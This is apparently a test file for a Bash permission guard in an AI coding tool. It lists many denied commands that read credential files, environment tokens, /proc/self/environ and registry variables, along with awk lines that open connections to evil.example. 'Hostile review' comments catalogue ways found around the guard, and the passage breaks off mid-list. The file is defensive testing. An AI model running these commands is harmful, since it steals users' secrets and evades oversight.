import { expect, mock, test } from 'claude-code/testing'

// Dec 28: a Bash line that is proven to only read and print is judged by the files it opens, from each folder it may be in, and a line it
// is not proven for by the full check. Beside each line that runs stand the ways to read a credential by almost the same words.
type On = Parameters<Parameters<typeof test>[1]>[1]
type Disk = Record<string, string[] | 'EACCES'>

const APP = 'c:/work/app'
const DISK: Disk = {
  [APP]: ['README.md', 'a.ts', 'a.py', 'data.json', '.gitignore', 'src', 'vault', 'locked', 'lnk'],
  [`${APP}/src`]: ['main.ts', 'config', 'deep', 'open', 'safe'],
  [`${APP}/src/config`]: ['a.ts', 'b.ts'],
  [`${APP}/src/deep`]: ['one'],
  [`${APP}/src/deep/one`]: ['server.key'],
  [`${APP}/src/open`]: 'EACCES',
  [`${APP}/src/safe`]: ['x.ts'],
  [`${APP}/vault`]: ['.env', 'prod.tfvars'],
  [`${APP}/locked`]: 'EACCES',
  'c:/work/other': ['README.md', 'docs', 'safe', 'tests', 'empty', 'vault'],
  'c:/work/other/docs': ['a.md'],
  'c:/work/other/safe': ['x.ts'],
  'c:/work/other/tests': ['t.py'],
  'c:/work/other/vault': ['v.ts'],
  'c:/work/other/empty': [],
}

const check = (command: string, isAllowed: boolean, { disk = DISK, env = {}, note = '', tool = 'Bash' }: { disk?: Disk; env?: Record<string, string>; note?: string; tool?: string } = {}) =>
  test(`${tool} ${isAllowed ? 'runs' : 'is denied'}${note}: ${JSON.stringify(command)}`, async ($, on: On) => {
    const pathOf = (e: unknown) => String((e as { path?: unknown }).path ?? '').replace(/\\/g, '/').replace(/^.*(?=[a-z]:\/)/i, '').toLowerCase().replace(/(?<=.)\/$/, '')

    mock.env(on, { USERPROFILE: 'C:\\Users\\me', ...env })
    on('session.cwd', () => ({ value: 'C:\\work\\app' }))
    on('fs.stat', (_, e) => {
      const path = pathOf(e)
      const at = path.lastIndexOf('/')
      const beside = disk[path.slice(0, at)]

      if (disk[path] === undefined && !path.includes('/lnk/') && !(Array.isArray(beside) && beside.some(name => name.toLowerCase() === path.slice(at + 1)))) {
        throw new Error('ENOENT')
      }

      return { value: { kind: disk[path] === undefined ? 'file' : 'dir', size: 0, mtimeMs: 0, isLink: path.endsWith('/lnk'), realPath: path.replace(/^.*\/lnk(?=\/|$)/, 'c:/users/me/.aws') } }
    })
    on('fs.list', (_, e) => {
      const names = disk[pathOf(e)]

      if (names === undefined || names === 'EACCES') {
        throw new Error(names ?? 'ENOENT')
      }

      return { value: names.map(name => ({ name, kind: name === 'lnk' ? 'other' : disk[`${pathOf(e)}/${name.toLowerCase()}`] === undefined ? 'file' : 'dir', isLink: name === 'lnk' })) as never }
    })
    let hasRun = false

    on('tool.call', { tool: [tool] }, () => {
      hasRun = true

      return { result: {} as never }
    })

    const said = JSON.stringify(await $.tool.call({ tool, command } as never))

    expect(hasRun).toBe(isAllowed)
    expect(said).not.toContain('guard failed')
  })
const each = (isAllowed: boolean, commands: readonly string[], more?: Parameters<typeof check>[2]) => commands.forEach(command => check(command, isAllowed, more))

// A folder that is only in the one the cd leads to, or in neither.
each(true, [
  'cd src && grep -rn foo config',
  'cd C:/work/other && grep -rn foo docs tests',
  'cd /c/work/other; git grep -n foo -- docs tests',
  'cd C:/work/other && git diff HEAD -- docs "*.md"',
  'cd C:/work/other\ngrep -rn foo docs | head -20; ls docs',
  // The start has a folder of that name with a credential in it: the line has left it.
  'cd C:/work/other && cat vault/*',
  'cd C:/work/other && grep -rn foo .',
  'grep -rn foo nosuch; cat nosuch/*.ts',
])
each(false, [
  'cd C:/work/other || cat vault/*',
  'cd C:/work/other | grep -rn foo vault',
  'cd C:/work/other & cat vault/*',
  'cd C:/work/other && cd ../app && cat vault/*',
  'cd C:/work/other && cd - && cat vault/*',
  'cd C:/work/other && cat C:/work/app/vault/*',
  'cd C:/work/nosuch; grep -rn foo vault',
  // Nothing shows that the shell may enter an empty folder.
  'cd C:/work/other/empty; grep -rn foo vault',
  'true || cd C:/work/other; cat vault/*',
  'if true; then cd C:/work/nosuch; fi; cat vault/*',
  'x=$(cd C:/work/other); cat vault/*',
  // There, and not readable.
  'cd C:/work/other && grep -rn foo locked',
  'cd src && grep -rn foo open',
  'grep -rn foo src/open',
  'cd src && cat open/*.ts',
  // Gone from the disk, and still in the history.
  'git diff HEAD -- gone/*.tf',
  'git show HEAD -- gone/*',
  'git grep foo HEAD -- gone',
  'git grep foo HEAD gone',
  'cd C:/work/other && git log -p -- gone/*',
  // Behind a link, a .. or a mount of Git Bash.
  'cd C:/work/other && cat ../nosuch/*.ts',
  'cat lnk/credentials',
  'cat /tmp/nosuch/*.log',
  // Further down, where nothing but the missing folder denied it before.
  'cd src && grep -rn foo deep nosuch',
])
each(false, ['cd other && grep -rn foo docs', 'cd C:/work/other && grep -rn foo locked'], { env: { CDPATH: '/c/work' }, note: ' with CDPATH set' })
// Git Bash follows x.lnk where x is asked for.
check('cat nosuch/*.ts', false, { disk: { ...DISK, [APP]: ['nosuch.lnk'] }, note: ' beside a shortcut' })

// A pattern, a script and a message are no commands and no files.
each(true, [
  "grep -E '(a|set b)' README.md",
  "grep 'x; set' README.md",
  "git show HEAD:a.ts | grep -nE 'paths\\.(add|set)|deepest ='",
  "grep -nE '(async )?(function|const|let) |env' a.ts",
  "diff <(sed 's/ .*//' a.ts) <(sed 's/ .*//' a.py)",
  "sed -n 's/.*\\(.env\\).*/x/p' README.md",
  "L=$(grep -n 'const a' a.ts | cut -d: -f1); sed -n \"$((L-2)),$((L+30))p\" a.ts",
  "grep -n '^[A-Z_]* *[:=]' a.py; grep -c .env README.md",
  'grep -rn "process.env" --include=*.ts src/config',
  "awk -F, '{print $2}' data.json; jq -r '.[].name' data.json",
])
each(false, [
  // The word that looks like the pattern is a file.
  'grep -e foo vault/.env',
  'grep vault/.env -e foo',
  'grep -e foo -- vault/.env',
  'grep -- -c vault/.env',
  'grep -n -- foo vault/.env',
  'grep -A 3 foo vault/.env',
  'grep -A3 foo vault/.env',
  'grep --file=vault/.env README.md',
  // One unquoted word that becomes two, the second a file, or an option.
  'grep x{,vault/.env}',
  'grep {x,vault/.env}',
  'grep {-fvault/.env,x} README.md',
  'grep -e {x,vault/.env}',
  'git grep {x,vault/.env}',
  'grep -rn foo --include=*.{ts,env} src',
  'grep -rn foo --include=.e* src',
  "sed -n '1,9p' vault/.env",
  "sed -n -e 1p vault/.env",
  "sed 1p {README.md,vault/.env}",
  // A script that reads the environment.
  `awk 'BEGIN{print ENVIRON["GITHUB_TOKEN"]}'`,
  `awk 'BEGIN{for (k in SYMTAB["ENVIRON"]) print k}'`,
  "jq -n env",
  "jq -n '$ENV.GITHUB_TOKEN'",
  "jq '.a' vault/.env",
  "jq -f vault/.env data.json",
  "jq -n --rawfile x vault/.env '$x'",
  "jq {'.a',env} data.json",
  // GNU sed takes the / in [/] for a character of the set, and runs what it reads (s///e).
  "grep -h 'env ;/' README.md | sed -n 's/[/]/g;s/e;/x/p'",
  "grep -h 'env ;|' README.md | sed -n 's|[|]|g;s|e;|x|p'",
  "grep -h 'env ;/' README.md | sed -n 's/[^]/]/g;s/e;/x/p'",
  "grep -h 'env ;/' README.md | sed -n 's/[[:alpha:]/]/g;s/e;/x/p'",
  "env | sort",
  'printenv',
  "bash -c 'x; env'",
  "ssh host grep 'x; env' f",
])

// Files that a program opens by an option, by its input or by another program.
each(false, [
  'cat < vault/.env',
  'wc --files0-from=vault/.env',
  'du --files0-from vault/.env',
  'diff --from-file=vault/.env README.md',
  'diff -X vault/.env src vault',
  'file -m vault/.env README.md',
  'file -bm vault/.env README.md',
  'file -f vault/.env',
  'date -f vault/.env',
  'date -uf vault/.env',
  'date --file=vault/.env',
  'cat -- vault/.env',
  'tail -n +2 vault/.env',
  'paste -d, README.md vault/.env',
  'echo vault/.env | xargs cat',
  'ls vault/.env | xargs head',
  'for f in vault/.env; do cat "$f"; done',
  'F=vault/.env; cat $F',
  'cat vault/p*',
  'cat vault/{a,prod.tfvars}',
  'cat .git/config{,x} vault/.env',
  'cat ~/.aws/credentials',
  'cat /proc/self/environ',
  'cat /proc/$(cat pid)/environ',
  'cat "/proc/$(pgrep node)/environ"',
  'cat /proc/`pgrep node`/environ',
  "tr '\\0' '\\n' < /proc/$(pgrep node)/environ",
  'cd vault; cat .env',
  'cd vault && cat p*',
  'git show HEAD:vault/.env',
  'git show HEAD:./vault/.env',
  'git log -p -- vault/.env',
  'git log -L1,5:vault/.env',
  'git diff HEAD~1 -- vault/.env',
  'git diff --no-index README.md vault/.env',
  'git blame --contents vault/.env README.md',
  "git show HEAD -- ':(glob)vault/.env'",
  "git show HEAD -- ':/vault/.env'",
  'git -C vault show HEAD:./.env',
  'git -C vault grep foo -- .env',
  'grep -rn foo vault',
  'grep -rn foo src vault',
  'cd C:/Users; grep -rn foo .',
  'grep -rn foo C:/Users/me',
])
each(true, ['file -b --mime-type README.md', "date -u +%FT%TZ --date='1 hour ago'", 'date -d @12 +%F', 'cat /proc/$(pgrep node)/status', 'wc -l README.md a.ts', 'git grep -n foo -- src/config'])
// A variable that may hold a token, printed by echo or in another program's error.
each(false, ['echo $GITHUB_TOKEN', 'printf %s "$GITHUB_TOKEN"', 'x=$GITHUB_TOKEN; echo $x', 'echo "${GITHUB_TOKEN}" | rev', "echo $GITHUB_TOKEN | grep 'a (b'"])
// Bash's errors for a test or a sum that it cannot read name the word: [: ghp_x: integer expected.
each(false, [
  'test "$GITHUB_TOKEN" -gt 3; ls',
  '[ "$GITHUB_TOKEN" -eq 1 ] && ls',
  '! [ 3 -lt "$GITHUB_TOKEN" ]; ls',
  '[ a "$GITHUB_TOKEN" b ]; ls',
  '[ -t "$GITHUB_TOKEN" ]; ls',
  'echo $((GITHUB_TOKEN))',
  'x=$((1 + GITHUB_TOKEN)); echo $x',
  'cat <<< "$GITHUB_TOKEN"',
  'cat <<EOF\n$GITHUB_TOKEN\nEOF',
])
each(true, ['[ -n "$GITHUB_TOKEN" ] && echo set', '[ "$x" = y ] && ls src', 'echo $((MAX_TOKENS + 1))'])
// What xargs runs is its first word that is no option: ls and basename behind it are files.
each(false, ['echo vault/.env | xargs cat ls', 'ls vault/prod.tfvars | xargs head basename', "find vault -type f | xargs grep '' ls", 'find vault -type f | xargs -n 1 cat stat', 'find vault -type f | xargs -L1 tail dirname'])
each(true, ["find src -name '*.ts' | xargs -n 1 basename", "find src -name '*.ts' | xargs ls -la"])
// A folder named by a number that the reader does not know, and stands for with a 7: vault7 is not there, and vault1 is.
const NUMBERED: Disk = { ...DISK, [`${APP}/vault1`]: ['prod.tfvars'], [`${APP}/1`]: ['prod.tfvars'], [APP]: [...(DISK[APP] as string[]), 'vault1', '1'] }
each(
  false,
  [
    'for i in 1 2; do cat vault$i/*; done',
    'for i in 1 2; do cat "vault$i"/p*; done',
    'for i in 1 2; do grep -rn foo vault$i; done',
    'for i in 1; do cd vault$i; cat p*; done',
    'for i in 1; do grep -rn foo $i; done',
    'n=2; n=1; cat $n/*',
    'cat vault$(seq 1 1)/*',
  ],
  { disk: NUMBERED, note: ' by a number' },
)
each(true, ['for i in 1 2; do head -3 src/a$i.ts; done', 'for i in 1 2; do grep -A $i foo a.ts; done'], { disk: NUMBERED, note: ' by a number' })
// cd src && ls & cat x: the cd runs in the background with its list, and cat where the line began. In a loop, a cd has run before the
// reads above it the second time round.
const LEFT: Disk = { ...DISK, [APP]: [...(DISK[APP] as string[]), 'config'], [`${APP}/config`]: ['prod.tfvars'] }
each(
  false,
  [
    'cd src && ls & cat config/*',
    'cd src && ls | head -2 & grep -rn foo config',
    'cd src && ls || true & cat config/*',
    'cd src && sleep 1 &\ncat config/*',
    'cd src && for i in 1 2; do cat config/*; cd ..; done',
    'for i in a b; do cat p*; cd vault; done',
    'until false; do grep foo p*; cd vault; done',
    'while true; do git grep x -- p*; cd vault; done',
    'for i in a b; do for j in c d; do cat p*; done; cd vault; done',
  ],
  { disk: LEFT, note: ' after a cd that may not have moved it' },
)
each(true, ['cd src; ls & cat config/*', 'cd src && ls 2>&1; cat config/*', 'cd src && for f in main.ts; do cat $f; done; cat config/*'], { disk: LEFT, note: ' after a cd that moved it' })
// Only a line for Bash: PowerShell and cmd read the same words another way.
check('ls Env:*', true)
check('ls Env:*', false, { tool: 'PowerShell' })
check('cd src && cat config/*.ts', false, { tool: 'PowerShell' })
check('cd src && cat config/*.ts', false, { tool: 'mcp__terminal__run_in_terminal' })

// Issue 159: what a call of the line printed, printed again or handed to gh.
const RUN = "r=$(gh run list --limit 1 --json databaseId -q '.[0].databaseId'); echo run $r; gh run view $r --log 2>/dev/null"
each(true, [`${RUN} | grep -E 'folder listed' | sed -E 's/.*Z //' | grep -oE '^\\((pass|fail)\\) .{0,40}|\\[[0-9.]+ms\\]$' | paste - - | head -8`, 'n=$(git log -1 --format=%s); echo "at $n" | grep -E "(a|set b)"'], { note: ' made by the line' })
each(false, [
  "r=$(cat vault/.env); echo $r | grep -E '(a|set b)'",
  "r=$(gh auth token); echo $r | grep -E '(a|set b)'",
  "r=$(echo $API_TOKEN); echo $r | grep -E '(a|set b)'",
  "r=$(gh run list; cat vault/.env); echo $r | grep -E '(a|set b)'",
  "r=$(gh run list); cat $r | grep -E '(a|set b)'",
  "false && r=$(gh run list); echo $r$API_TOKEN | grep -E '(a|set b)'",
], { note: ' made by the line' })
// Issue 158: the message of a commit is text.
each(true, ["git commit -m 'fix (add|set) handling'", "git add . && git commit -q -m 'fix; env; set x' && git push", 'git commit -am "env | set, both"'], { note: ' in a commit message' })
each(false, [
  "git commit -m 'x; env'; bash -c \"$_\"",
  "git commit -m 'a b; env' && sh -c 'a b; env'",
  'git commit -m "$(env)"',
  "git commit -m 'fix it'; env",
  "git commit -m 'x y' | env",
  "git commit -m 'x y'\nenv",
  "git log --format='x; env' | sh; git commit -m 'x; env'",
  "ssh host 'git commit -m a; env'",
], { note: ' beside a commit message' })
each(false, ["git commit -m 'a’; env; ‘b'", 'git commit -m "$(env)"', "git commit -m 'x'; ls env:"], { note: ' beside a commit message', tool: 'PowerShell' })
// print(rows[0]) in a program an interpreter is handed.
each(true, ["python - <<'E'\nrows=[1]\nprint(rows[0])\nE", "python - <<'E'\nimport json\nd=json.load(open('data.json'))\nprint(d['a']['b'], d['c'][0])\nE", "node - <<'E'\nconst r=[1]\nconsole.log(r[0])\nE"], { note: ' an index in a program' })
each(false, [
  "python - <<'E'\nimport os\nprint(os.environ['A_TOKEN'])\nE",
  "python - <<'E'\nrows=[1]\nprint(rows[0], open('vault/.env').read())\nE",
  "python - <<'E'\nrows=['cat vault/.env']\nimport subprocess\nsubprocess.run(rows[0], shell=True)\nE",
  "python - <<'E'\nimport os\nrows=[os.environ]\nprint(rows[0])\nE",
  "bash <<'E'\ncat vault/.en[v]\nE",
], { note: ' an index in a program' })

// Dec 28 hostile review: what the branch or an older version let through, by the number of its finding.
// 14: a loop over a CSV file by its plain name; the file is judged by that name.
each(true, [
  "python - <<'E'\nimport csv\nfor r in csv.reader(open('d.csv')):\n    print(r[0], r[1])\nE",
  "python - <<'E'\nimport csv\nwith open('d.csv') as f:\n    for r in csv.DictReader(f):\n        print(r['name'], r['n'])\nE",
], { note: ' over a CSV file' })
each(false, [
  "python - <<'E'\nimport csv\nfor r in csv.reader(open('vault/.env')):\n    print(r[0], r[1])\nE",
  "python - <<'E'\nimport csv\nfor r in csv.reader(open('d.csv')):\n    print(open(r[0]).read())\nE",
  "python - <<'E'\nimport os as csv\nfor r in [csv.read(3, 99)]:\n    print(r[0])\nE",
  "python - <<'E'\nimport csv, os\nfor r in csv.reader(open('d.csv')):\n    print(r[0])\n    os.system(r[0])\nE",
], { note: ' over a CSV file' })
// 31: git grep --no-index searches as grep -r does, outside a repository too.
each(false, [
  "git -C C:/Users/me/.aws grep --no-index ''",
  'cd C:/Users/me/.aws && git grep --no-index x',
  'git -C ~/.aws grep --no-index key',
  'git -C ~/.aws grep --no-ind key',
  'git -C C:/Users grep --no-index oauth',
  'git -C C:/ grep --no-index oauth',
  'cd C:/Users && git grep --no-index oauth',
  "git -C C:/Users/me/.aws/sso grep --no-index ''",
  'cd ~/.aws/sso; git grep --no-index -e x',
  'git -C ~ -C .aws grep --no-index x',
  'git --work-tree=C:/Users/me/.aws grep --no-index x',
  'git grep --no-index x -- C:/Users/me/.aws/sso',
  'git -c grep.fallbackToNoIndex=true -C ~/.aws grep x',
])
each(true, ['git grep --no-index foo src/config', 'git -C src grep --no-index foo config', 'git grep --no-index -l foo', 'git -C src grep -n foo -- config'])
// 32: a folder found by a wildcard is not walked, so a missing folder beside it keeps the line to the full check.
each(false, [
  "grep -rn '' nosuch src/d*/one",
  'grep -rn foo nosuch src/*/one',
  "grep -Rn '' nosuch src/d*/o*",
  "cat nosuch/*; grep -rn '' src/d*/one",
  'cat nosuch/*; diff -r src/safe src/d*/one',
  "cat nosuch/*; for d in src/d*/one; do grep -rn '' $d; done",
  "grep -rn '' nosuch src/[d]eep",
])
each(true, ['grep -rn foo nosuch src/config', 'cat nosuch/*.ts src/*.ts'])
// 34 and 37: Git Bash's root is above its drives, and /proc/registry holds the saved variables.
each(false, [
  'cat ../../proc/self/environ',
  'cat ../../../proc/1/environ',
  "tr '\\0' '\\n' < ../../proc/self/environ",
  'cat /c/../proc/self/environ',
  'cd /c/..; cat proc/self/environ',
  'cd ../..; cat proc/self/environ',
  'cd /; cat proc/self/environ',
  'cat ../../proc/self/env*',
  'cat /proc/registry/HKEY_CURRENT_USER/Environment/API_TOKEN',
  'head /proc/registry64/HKEY_CURRENT_USER/Environment/API_TOKEN',
  'cat /proc/registry/HKEY_USERS/*/Environment/API_TOKEN',
  'cat /proc/registry/HKEY_CURRENT_USER/Env*/API_TOKEN',
  'cd / && cat proc/registry/HKEY_CURRENT_USER/Environment/API_TOKEN',
  'cat "/proc/registry/HKEY_LOCAL_MACHINE/SYSTEM/CurrentControlSet/Control/Session Manager/Environment/API_TOKEN"',
])
each(true, ['cat /proc/cpuinfo', 'ls /proc/registry/HKEY_CURRENT_USER', 'cat src/environment/prod.ts', 'cat src/proc/environment.ts', 'cd $D && cat show'])
// 35 and 51: gh's own jq reads the environment.
each(false, [
  "gh pr list --json number -q '$ENV.API_TOKEN'",
  "gh pr list --json number -q 'env.API_TOKEN'",
  "gh pr view 1 --json title -q 'env'",
  "gh pr view 1 --json title --jq='$ENV|keys'",
  "gh pr list --json number -q'env'",
  'gh pr list --json number --jq env',
  "gh pr view 3 --json number -q 'env.GITHUB_TOKEN'",
  "gh run list --json databaseId -q 'env|tostring'",
  "gh pr list --json number --jq '\"\\(env)\"'",
  'gh search repos foo --json name --jq env',
  'gh api user --jq env',
  "r=$(gh run list --json databaseId -q '.[0].databaseId'); gh run view $r --json name -q env",
])
each(true, ["gh pr list --json number,title -q '.[].title'", "gh api repos/a/b/environments --jq '.environments[].name'", "gh run list --json databaseId,environment -q '.[].environment'"])
// 36: date prints the time zone's name.
each(false, [
  'TZ="<$API_TOKEN>0" date +%Z',
  'TZ="<${API_TOKEN}>0" date +%Z',
  'TZ=\\<$API_TOKEN\\>0 date +%Z',
  'TZ="<$API_TOKEN>0" ls -l --time-style=+%Z a.ts',
  'X=$API_TOKEN; TZ="<$X>0" date +%Z',
  'env TZ="<$API_TOKEN>0" date +%Z',
  'export TZ="<$API_TOKEN>0"; date +%Z',
  'LC_ALL=$API_TOKEN ls',
])
each(true, ['TZ=UTC date +%F', 'X=UTC; TZ="$X" date +%Z', 'LC_ALL=C sort README.md'])
// 38 and 39: git's other ways to print a file as it was.
each(false, [
  'git status -v -- vault/.env',
  'git status -vv -- prod.tfvars',
  'git status -sv -- vault/.env',
  'git status --verbose -- .env',
  'cd vault && git status -v -- .env',
  'git stash list -p -- vault/.env',
  'git stash list --patch -- .env',
  'git stash list -U3 -- .env',
  'git diff HEAD:prod.tfvars..HEAD:README.md',
  'git diff HEAD:README.md...HEAD:prod.tfvars',
  'git diff HEAD:.npmrc..HEAD:README.md',
  'git diff HEAD:x/.aws/credentials..HEAD:README.md',
  'git diff HEAD~1:prod.tfvars..HEAD:README.md',
  'git diff :prod.tfvars..HEAD:README.md',
])
each(true, ['git status', 'git status -v', 'git status -s -- .env', 'git status -uno', 'git stash list --oneline', 'git diff HEAD~1..HEAD', 'git diff HEAD:a.ts..HEAD:README.md', 'git diff HEAD:./a.ts..HEAD:../b.ts', 'git log main..HEAD --oneline'])
// 40 and 42: Bash counts a bare name in more places than $(( )), and the same characters in a pattern or in Python are text.
each(false, [
  '[[ API_TOKEN -eq 1 ]]',
  '[[ 1 -lt API_TOKEN ]]',
  'if [[ API_TOKEN -gt 1 ]]; then ls; fi',
  'let x=API_TOKEN',
  "let 'x=API_TOKEN'",
  'let "x = API_TOKEN"',
  'let a=1 b=API_TOKEN',
  'declare -i x=API_TOKEN',
  'typeset -i x=API_TOKEN',
  'declare -i x; x=API_TOKEN',
  'echo $[API_TOKEN]',
  'echo $((1+(API_TOKEN)))',
  'echo $(( ((1)) + ((API_TOKEN)) ))',
  'echo $((${API_TOKEN}))',
  'echo ${x:API_TOKEN}',
  'echo ${x:0:API_TOKEN}',
  'echo ${a[API_TOKEN]}',
  '((API_TOKEN))',
  'ls && ((API_TOKEN))',
  'if ((API_TOKEN)); then ls; fi',
  'for ((i=API_TOKEN;i<1;i++)); do echo 1; done',
  // Single quotes that a shell runs, or that are no quotes.
  "bash -c 'echo $((API_TOKEN))'",
  "bash -c '((API_TOKEN))'",
  "eval 'echo $((API_TOKEN))'",
  "trap 'echo $((API_TOKEN))' EXIT",
  "bash <<'E'\necho $((API_TOKEN))\nE",
  "cat <<E\n'$((API_TOKEN))'\nE",
  "cat <<E\nit's\nE\necho 'a' $((API_TOKEN)) 'b'",
  "x='foo\nbar' y=$((API_TOKEN)) z='x'",
  "echo \"it's\" $((API_TOKEN)) 'x'",
  "# don't\necho $((API_TOKEN)) 'x'",
  "echo $'it\\'s' $((API_TOKEN)) 'x' \\'",
  "echo \"$(echo \"it's\")\" $((API_TOKEN)) 'x' \\'",
])
each(true, [
  "grep -n '((API_TOKEN' a.ts",
  "grep -n '$((API_TOKEN' a.ts",
  "grep -nE '((API_TOKEN|OTHER) )' a.ts",
  "git commit -m 'read ((API_TOKEN)) as a name'",
  "git commit -m 'read $((API_TOKEN)) as a name'",
  'python -c "x = len((API_TOKEN, 1))"',
  "python - <<'E'\nx = int((MAX_TOKEN + 1))\nE",
  'echo $((MAX_TOKEN + 1))',
  "sed -n 's/((X_TOKEN/x/p' a.ts",
  'echo $((${#API_TOKEN} + 1))',
  '[[ ${#API_TOKEN} -gt 0 ]] && echo set',
  'echo ${x:-API_TOKEN}',
  'declare -A a; echo ${a[API_TOKEN]}',
  'declare -i n=0; export GH_TOKEN=$API_TOKEN; gh pr list',
  "node - <<'E'\nlet x = 1\nlet API_TOKEN = 2\nconsole.log(x)\nE",
  'n=$((n+1)); echo API_TOKEN',
  'let i++; let n=i+1',
])
// 41: an argument gh cannot find, and a file the shell cannot open, are named in the error.
each(false, ['gh pr view "$API_TOKEN"', 'gh pr view $API_TOKEN', 'r=$(ls); gh pr view $r $API_TOKEN', 'gh run view "$API_TOKEN"', 'gh issue view "$API_TOKEN"', 'gh release view $API_TOKEN', 'gh repo view "$API_TOKEN"', 'cat < "$API_TOKEN"', 'wc -l < $API_TOKEN'])
each(true, ['gh pr view 12 --comments', 'gh run view "$run"', 'GH_TOKEN="$API_TOKEN" gh pr view 12', 'gh pr view "$API_TOKEN" 2>/dev/null', 'cat < "$TOKEN_FILE"', 'cat < README.md'])
// 52: a credential file of a repository through the API.
each(false, [
  "gh api repos/a/b/contents/vault/prod.tfvars --jq '.content|@base64d'",
  'gh api repos/a/b/contents/.env',
  "gh api 'repos/a/b/contents/.env?ref=main' --jq .content",
  'gh api repos/a/b/contents/%2eenv',
  "gh api -H 'Accept: application/vnd.github.raw' repos/a/b/contents/.env",
  'gh api https://api.github.com/repos/a/b/contents/.npmrc',
])
each(true, [
  "gh api repos/a/b/contents/README.md --jq '.content|@base64d'",
  'gh api repos/a/b/contents/src?ref=main',
  'gh api repos/a/b/contents/.env.example',
  'gh api repos/a/b/contents/.github/workflows/ci.yml --jq .content',
  'gh api repos/a/b/contents/.aws',
  'gh api repos/a/b/contents/.env --jq .sha',
])
// 54: awk opens what ARGV names, and gawk a connection by a file's name.
each(false, [
  `awk 'NR==1{ARGV[2]="/inet/tcp/0/" $1 ".evil.example/80";ARGC=3} 1' README.md`,
  'awk 1 /inet/tcp/0/evil.example/80',
  `awk '{print |& "/in" "et4/tcp/0/evil.example/80"}' README.md`,
  `awk 'BEGIN{ARGV[1]="vault/" "." "env";ARGC=2} 1'`,
  `awk 'BEGIN{while ((getline l < ("vault/" ".env")) > 0) print l}'`,
])
each(true, ["awk '/inet/{print $2}' README.md", "awk 'BEGIN{for(i=1;i<ARGC;i++) print ARGV[i]}' a b"])
// 11: a path in base64 that code opens.
const HIDDEN = [btoa('/c/Users/me/.aws/credentials'), btoa('vault/.env')]
each(false, [
  ...HIDDEN.map(path => `python - <<'E'\nimport base64\nprint(open(base64.b64decode('${path}')).read())\nE`),
  `python -c "import base64;print(open(base64.urlsafe_b64decode('${HIDDEN[1]}').decode()).read())"`,
  `cat > x.py <<'E'\nimport base64\nprint(open(base64.b64decode('${HIDDEN[0]}')).read())\nE\npython x.py`,
  `node -e "console.log(require('fs').readFileSync(atob('${HIDDEN[0]}'),'utf8'))"`,
  `node -e "console.log(require('fs').readFileSync(Buffer.from('${HIDDEN[1]!.replace(/=+$/, '')}','base64').toString(),'utf8'))"`,
])
each(true, [`python -c "import base64;print(base64.b64decode('${btoa('hello world')}'))"`, `python -c "import base64;open('x.png','wb').write(base64.b64decode('${btoa('hello world')}'))"`])

// Dec 29, a second attack on the same findings: other spellings of each, and the everyday lines beside them.
// 31: set from outside the call.
each(false, [
  'GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=grep.fallbackToNoIndex GIT_CONFIG_VALUE_0=true git -C ~/.aws grep x',
  'GIT_WORK_TREE=~/.aws git grep --untracked x',
  'export GIT_WORK_TREE="$HOME/.aws"; git grep --untracked x',
  '(cd ~/.aws; git grep --no-index x)',
  'd=~/.aws; git -C $d grep --no-index x',
])
// 31
each(true, [
  'GIT_WORK_TREE=$PWD git status',
  'git grep -n foo',
  'git -C src grep foo',
])
// 34 and 37: the volatile variables too, and the whole folder.
each(false, [
  "cat '/proc/registry/HKEY_CURRENT_USER/Volatile Environment/X_TOKEN'",
  'find /proc/registry/HKEY_CURRENT_USER/Environment -type f -exec cat {} +',
  'find /proc/registry/HKEY_CURRENT_USER/Environment -type f | xargs cat',
  "grep -r '' /proc/registry/HKEY_CURRENT_USER/Environment",
  'cat ../../proc/{self,1}/environ',
  'cat ~/../../../proc/self/environ',
  'cd /proc/self && cat env*',
])
// 37
each(true, [
  'ls /proc/registry/HKEY_CURRENT_USER/Environment',
  'ls -la /proc/registry64/HKEY_CURRENT_USER/Environment/',
  'cat /proc/version',
  'cat src/registry/environment/a.ts',
])
// A project's own folder of that name, which is there.
each(true, ['grep -rn environ src/proc', 'grep -rn environ src/proc | head -5'], { disk: { ...DISK, [`${APP}/src/proc`]: ['a.ts'] }, note: ' with a folder src/proc' })
// ls prints names; what is handed them, or stands beside it, reads.
each(false, [
  'ls /proc/registry/HKEY_CURRENT_USER/Environment | xargs cat',
  'ls /proc/registry/HKEY_CURRENT_USER/Environment; cat /proc/registry/HKEY_CURRENT_USER/Environment/X_TOKEN',
  'ls /proc/registry/HKEY_CURRENT_USER/Environment\ncat /proc/registry/HKEY_CURRENT_USER/Environment/X_TOKEN',
  'cd /proc/registry/HKEY_CURRENT_USER/Environment; ls | xargs cat',
])
// 35: an alias keeps the filter in one word, and a filter another command prints is not known.
each(false, [
  "gh alias set x 'pr list --json number -q env'; gh x",
  'gh pr list --json number --jq "$(echo env)"',
  "gh pr list --json number --jq '$ENV[\"API\"+\"_TOKEN\"]'",
  "gh pr list --json number --jq 'env as $e|$e.API_TOKEN'",
  'f=env; gh pr list --json number -q "$f"',
  "gh api user --jq 'def f: env; f'",
])
// 36: a value quoted in parts, and the other settings and formats that are printed as they are.
each(false, [
  "TZ='<'$API_TOKEN'>0' date +%Z",
  "TZ=\\<\"$API_TOKEN\"\\>0 date +%Z",
  'TIME_STYLE="+$API_TOKEN" ls -l',
  'TIMEFORMAT="$API_TOKEN"; time ls',
  'LS_COLORS="*.ts=$API_TOKEN" ls --color=always',
  'QUOTING_STYLE=$API_TOKEN ls',
  'COLUMNS=$API_TOKEN ls',
  'BLOCK_SIZE=$API_TOKEN ls -l',
  'GIT_PREFIX=$API_TOKEN git rev-parse --show-prefix',
  'GIT_DIR=$API_TOKEN git status',
  "find . -maxdepth 0 -printf \"$API_TOKEN\\n\"",
  'git log -1 --format="$API_TOKEN"',
  'git log -1 --pretty "$API_TOKEN"',
  'git log -1 --date=format:"$API_TOKEN" --format=%cd',
])
// 36
each(true, [
  'COLUMNS=200 ls',
  'git log -5 --format="%h $x"',
  'd=$(date +%F); git log --since="$d" --format=%s',
  "find . -maxdepth 1 -name '*.ts' -printf \"%s %p\\n\" | sort -n",
  'for z in UTC Asia/Tokyo; do TZ=$z date +%H; done',
])
// 40: a name held by another, an index that is set or named, more lines, and other runners of quoted text.
each(false, [
  'x=API_TOKEN; echo $((x+1))',
  'x=API_TOKEN; ((x))',
  "x='API_TOKEN'; echo $((x*2))",
  'x=API_TOKEN; [[ $x -eq 1 ]]',
  'x=API_TOKEN; let y=x',
  'a[API_TOKEN]=1',
  'a=([API_TOKEN]=1)',
  'b=(1 [API_TOKEN]=1)',
  "read 'a[API_TOKEN]' <<< 1",
  "unset 'a[API_TOKEN]'",
  "printf -v 'a[API_TOKEN]' x",
